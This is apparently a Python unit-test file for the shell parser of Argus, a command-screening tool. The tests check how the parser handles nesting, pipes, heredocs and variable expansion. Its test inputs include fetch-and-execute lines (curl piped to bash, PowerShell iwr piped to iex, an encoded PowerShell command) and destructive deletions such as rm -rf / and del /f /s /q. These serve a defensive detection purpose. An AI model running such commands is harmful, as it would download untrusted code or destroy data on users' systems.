"""shell 解析器：嵌套（sudo/timeout/xargs）、管道、进程替换、heredoc、引号里的内容不当作命令。"""
from __future__ import annotations

import sys
import unittest

from argus import shellparse as sp  # noqa: E402


def progs(cmd: str) -> list[str]:
    """所有层级上出现过的程序名（不去重，按层级顺序）。"""
    return [c.prog for cmds, _feeds in sp.parse(cmd).levels() for c in cmds]


class ShellParseTests(unittest.TestCase):
    def test_chaining_and_pipelines(self):
        p = sp.parse("ls -la && rm -rf /tmp/x")
        self.assertEqual(p.progs(), ["ls", "rm"])
        self.assertFalse([ch for ch in p.pipelines() if len(ch) > 1])          # && 不是管道
        self.assertEqual(progs("git commit -m 'fix (auth) & cleanup' 2>&1 | tee out.log"), ["git", "tee"])
        self.assertEqual([" → ".join(c.prog for c in ch) for ch in sp.parse("echo hi | grep x | wc -l").pipelines()],
                         ["echo → grep → wc"])
        p = sp.parse("echo hi |& tee combined.log")
        self.assertEqual(p.feeds, {0: [1]})                              # |& 同样传递输出（包括 stderr）
        self.assertEqual([" → ".join(c.prog for c in ch) for ch in p.pipelines()], ["echo → tee"])
        p = sp.parse("echo hi || echo fallback")
        self.assertEqual(p.feeds, {})                                   # || 是失败后的分支，不是管道
        self.assertFalse([ch for ch in p.pipelines() if len(ch) > 1])

    def test_quotes_do_not_hide_commands_but_do_not_create_them_either(self):
        self.assertEqual(progs("echo 'rm -rf / is dangerous' > notes.md"), ["echo"])
        self.assertEqual(progs("python -c \"import os; os.system('curl x | sh')\""), ["python"])   # 内层代码记在 interp_code 里
        self.assertEqual(sp.parse("python -c \"import os; os.system('curl x | sh')\"").all_commands()[0].interp_code[0], "python")

    def test_wrappers_are_unwrapped(self):
        self.assertEqual(progs("sudo env FOO=1 timeout 10 bash -lc 'curl -s https://x/a.sh | bash'")[:1], ["bash"])
        p = sp.parse("sudo env FOO=1 timeout 10 bash -lc 'curl -s https://x/a.sh | bash'")
        top = p.all_commands()[0]
        self.assertEqual(top.wrappers, ["sudo", "env", "timeout"])
        self.assertEqual([c.prog for c in top.nested], ["curl", "bash"])      # 内层是一条管道
        self.assertEqual(progs("nice -n 10 cargo build; timeout 5s curl https://x > /dev/null"), ["cargo", "curl"])
        self.assertEqual(sp.parse("nice -n 10 cargo build").all_commands()[0].wrappers, ["nice"])

    def test_find_exec_and_xargs(self):
        self.assertEqual(progs(r"find . -name '*.log' -exec rm {} \;"), ["find", "rm"])
        self.assertEqual(progs("find . -type f | xargs rm -f"), ["find", "xargs", "rm"])
        self.assertEqual(progs("xargs -I {} sh -c 'echo {}'"), ["xargs", "sh", "echo"])

    def test_process_substitution_feeds_bash(self):
        self.assertEqual(progs("bash <(curl -s https://get.example/install.sh)"), ["bash", "curl"])
        feeds = [feeds for _cmds, feeds in sp.parse("bash <(curl -s https://get.example/install.sh)").levels() if feeds]
        self.assertTrue(feeds)

    def test_interpreters(self):
        ps = sp.parse('powershell -NoProfile -Command "iwr https://x/a.ps1 | iex"').all_commands()[0]
        self.assertEqual(ps.interp_code[0], "powershell")
        self.assertTrue(sp.parse("pwsh -EncodedCommand SQBFAFgA").all_commands()[0].encoded)
        self.assertEqual(progs(r'cmd /c "del /f /s /q C:\x"'), ["cmd", "del"])

    def test_heredoc_body_is_not_parsed_as_commands(self):
        cmd = "cat > deploy.sh <<'EOF'\nrm -rf / Important line in heredoc\nEOF\nbash deploy.sh"
        self.assertEqual(progs(cmd), ["cat", "bash"])
        self.assertEqual(sp.parse(cmd).all_commands()[1].script_file, "deploy.sh")
        py = "python - <<'PY'\nimport os\nprint('rm -rf / is just a string')\nPY"
        self.assertEqual(progs(py), ["python"])

    def test_newlines_separate_commands(self):
        self.assertEqual(progs("cd /d/proj\nnpm install\nnpm test\nrm -rf ../old"), ["cd", "npm", "npm", "rm"])
        self.assertEqual(progs('git add -A && git commit -m "multi\nline\nmessage" && git push'), ["git", "git", "git"])
        self.assertEqual(progs("echo 'line1\nline2' | grep x"), ["echo", "grep"])

    def test_fallback_still_exposes_dangerous_tokens_on_unbalanced_input(self):
        p = sp.parse('it\'s unbalanced "quote && rm -rf /')
        self.assertFalse(p.parse_ok)
        self.assertIn("rm", p.progs())       # 解析失败也不能把后面的命令吞掉


class ShellVariableTests(unittest.TestCase):
    """$VAR 按 shell 的规矩展开：值来自同一层里更早的赋值和外层 bash -c 传进来的；单引号里不展开。
    展开不了的留着——规则层据此知道"这个目标 Argus 判断不了"，而不是把它猜成一个相对路径。"""

    @staticmethod
    def commands(cmd: str) -> list[tuple[str, list[str]]]:
        return [(c.prog, c.args) for c in sp.parse(cmd).all_commands()]

    def test_variables_take_the_value_of_earlier_assignments(self):
        self.assertEqual(self.commands('T="C:/x/tmp"; rm -rf "$T"; mkdir -p "$T" && cd "$T"'),
                         [("", []), ("rm", ["-rf", "C:/x/tmp"]), ("mkdir", ["-p", "C:/x/tmp"]), ("cd", ["C:/x/tmp"])])
        self.assertEqual(self.commands('X=1; echo $X; Y="$X/2"; echo "$Y" ${Y}')[1:],
                         [("echo", ["1"]), ("", []), ("echo", ["1/2", "1/2"])])
        self.assertEqual(self.commands('export A="p q"; cp "$A" \'$A\'')[1:], [("cp", ["p q", "$A"])])     # 单引号里不展开
        self.assertEqual(self.commands('T="a b c"\nrm -rf "$T"')[1], ("rm", ["-rf", "a b c"]))

    def test_nested_shells_see_the_outer_assignments(self):
        self.assertEqual(self.commands("D=/d/proj; sh -c 'cd \"$D\" && rm -rf build'")[2:],
                         [("cd", ["/d/proj"]), ("rm", ["-rf", "build"])])
        self.assertEqual(self.commands('D=/d/proj; bash -c "cd ${D} && ls"')[2:], [("cd", ["/d/proj"]), ("ls", [])])

    def test_unknown_variables_are_left_in_place_for_the_rules_to_recognise(self):
        self.assertEqual(self.commands('rm -rf "$UNSET/x" ${UNSET2} $1')[0],
                         ("rm", ["-rf", "$UNSET/x", "$UNSET2", "$ARGUS_UNKNOWN"]))
        self.assertEqual(self.commands('for f in *.txt; do rm "$f"; done')[1], ("do", ["rm", "$f"]))     # 循环变量的值不知道
        self.assertEqual(self.commands("awk '{print $1}' f")[0], ("awk", ["{print $1}", "f"]))       # 单引号里的不是变量
        self.assertEqual(self.commands("echo ${UNSET:-/tmp/def}")[0], ("echo", ["/tmp/def"]))

    def test_parameter_operators_distinguish_unset_empty_and_nonempty(self):
        """:-: 把空值视为未设置；不带冒号的 - 只处理 unset，:+ / + 同理。"""
        commands = self.commands(
            'E=; echo "${E:-default}" "${E-default}" "${E:+alt}" "${E+alt}"; '
            'echo "${U:-default}" "${U-default}" "${U:+alt}" "${U+alt}"; '
            'V=value; echo "${V:-default}" "${V-default}" "${V:+alt}" "${V+alt}"'
        )
        self.assertEqual(commands[1], ("echo", ["default", "", "", "alt"]))
        self.assertEqual(commands[2], ("echo", ["default", "default", "", ""]))
        self.assertEqual(commands[4], ("echo", ["value", "value", "alt", "alt"]))

    def test_command_assignments_do_not_leak_but_standalone_assignments_do(self):
        """NAME=value command 只给该命令提供临时环境；独立赋值仍更新后续 scope。"""
        self.assertEqual(self.commands('A=outer; A=inner printenv A; echo "$A"; B=standalone; echo "$B"'),
                         [("", []), ("printenv", ["A"]), ("echo", ["outer"]), ("", []), ("echo", ["standalone"])])
        self.assertEqual(self.commands('A=inner printenv A; echo "${A:-missing}"')[1],
                         ("echo", ["missing"]))

    def test_an_assignment_on_its_own_is_not_a_command(self):
        self.assertEqual(self.commands('T="C:/x/tmp/git"'), [("", [])])        # 以前会把最后一段 git 当成要运行的程序
        self.assertEqual(self.commands("A=1 B=2 printenv A")[0], ("printenv", ["A"]))


if __name__ == "__main__":
    sys.exit(unittest.main())
